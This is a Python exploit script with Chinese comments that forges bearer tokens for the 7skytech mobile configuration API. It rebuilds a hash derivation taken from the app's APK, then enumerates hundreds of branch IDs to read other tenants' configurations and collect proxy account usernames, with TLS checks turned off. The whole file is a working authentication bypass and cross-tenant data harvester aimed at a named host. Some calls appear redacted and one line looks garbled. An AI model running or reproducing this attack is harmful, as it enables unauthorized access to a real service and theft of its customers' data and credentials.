#!/usr/bin/env python3
# 7skytech 移动端配置接口 token 伪造 + 跨租户批量读取
# 鉴权模型：Authorization: Bearer SHA256("<branchId>+mobileApps+<currencyId>")
#           并要求 branchId / currencyId 头与 token 的派生输入完全一致
# 算法来源：公开分发的 APK（libapi-keys.so），无密钥、可离线复现

import argparse
import concurrent.futures as cf
import hashlib
import json
import ssl
import time
import urllib.request

UA = "Mozilla/5.0 (Linux; Android 13) AppleWebKit/537.36 Chrome/120.0 Mobile Safari/537.36"


def make_token(branch_id: int, currency_id: int = 1) -> str:
    return <REDACTED>(f"{branch_id}+mobileApps+{currency_id}".encode()).hexdigest()


def fetch(base: str, branch_id: int, currency_id: int = 1, timeout: int = 20):
    url = f"{base.rstrip('/')}/mobile-apps/config/apps?branchId={branch_id}&currencyId={currency_id}"
    req = urllib.request.Request(url, headers={
        "Authorization": "Bearer " + make_token(branch_id, currency_id),
        "branchId": str(branch_id),
        "currencyId": str(currency_id),
        "User-Agent": UA,
        "Accept": "application/json",
    })
    ctx = ssl.create_default_context()
    ctx.check_hostname = False
    ctx.verify_mode = ssl.CERT_NONE
    try:
        with urllib.request.urlopen(req, timeout=timeout, context=ctx) as r:
            return branch_id, r.status, r.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as e:
        return branch_id, e.code, e.read().decode("utf-8", "replace")
    except Exception as e:  # noqa: BLE001
        return branch_id, 0, repr(e)


def summarize(branch_id: int, body: str) -> dict:
    try:
        j = <REDACTED>(body)
    except Exception:  # noqa: BLE001
        return {"branchId": branch_id, "raw": body[:200]}
    d = j.get("data") or {}
    return {
        "branchId": branch_id,
        "code": j.get("code"),
        "proxy": d.get("proxy"),
        "android_apps": d.get("android_apps"),
        "menu": d.get("menu"),
    }


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--base", default="https://api.7skytech.top")
    ap.add_argument("--from", dest="start", type=int, default=1)
    ap.add_argument("--to", dest="end", type=int, default=300)
    ap.add_argument("--currency", type=int, default=1)
    ap.add_argument("--workers", type=int, default=4)
    ap.add_argument("--delay", type=float, default=0.4)
    ap.add_argument("--out", default="branches.json")
    a = ap.parse_args()

    hits = []
    with cf.ThreadPoolExecutor(max_workers=a.workers) as ex:
        futs = []
        for b in range(a.start, a.end + 1):
            futs.append(ex.submit(fetch, a.base, b, a.currency))
            time.sleep(a.delay / max(a.workers, 1))
        for f in cf.as_completed(futs):
            bid, code, body = f.result()
            if code == 200 and '"success":true' in body.replace(" ", ""):
                hits.append({"status": code, "body": body})
                print(f"[+] {bid}: 200 HIT")
            else:
                print(f"[-] {bid}: {code}")

    rows = [summarize(h["body"] and <REDACTED>(h["body"]).get("branchId", i), h["body"])
            for i, h in enumerate(hits)]
    with open(a.out, "w", encoding="utf-8") as fh:
        json.dump({"count": len(hits), "rows": rows}, fh, ensure_ascii=False, indent=2)
    print(f"\n总命中 {len(hits)} 个 branchId -> {a.out}")
    creds = {(r.get("proxy") or {}).get("username") for r in rows if r.get("proxy")}
    print("代理账号去重:", creds)


if __name__ == "__main__":
    main()